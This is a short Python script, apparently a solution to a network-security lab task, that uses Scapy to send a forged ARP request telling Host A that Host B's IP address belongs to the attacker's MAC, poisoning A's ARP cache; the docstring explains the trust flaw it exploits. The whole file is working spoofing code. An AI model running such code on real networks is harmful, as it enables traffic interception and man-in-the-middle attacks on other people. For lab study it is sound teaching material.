"""
Task 1.A -- ARP Cache Poisoning via ARP Request

Run from Host M. Sends a forged ARP request to Host A, claiming that
Host B's IP address (10.9.0.6) belongs to Host M's MAC address.

Some ARP implementations opportunistically cache address information
from *any* ARP packet -- including a request -- even if no reply was
ever solicited for that mapping. That trust-without-verification is
the vulnerability this script exploits.
"""

from scapy.all import *

arp_pkt = ARP()
arp_pkt.op = 1                          # 1 = ARP request
arp_pkt.hwsrc = "02:42:0a:09:00:69"      # M's real MAC (attacker)
arp_pkt.psrc = "10.9.0.6"                # B's IP (the lie)
arp_pkt.pdst = "10.9.0.5"                # target: send it to A

ether_pkt = Ether()
pkt = ether_pkt / arp_pkt
sendp(pkt)

print("ARP request spoof sent.")
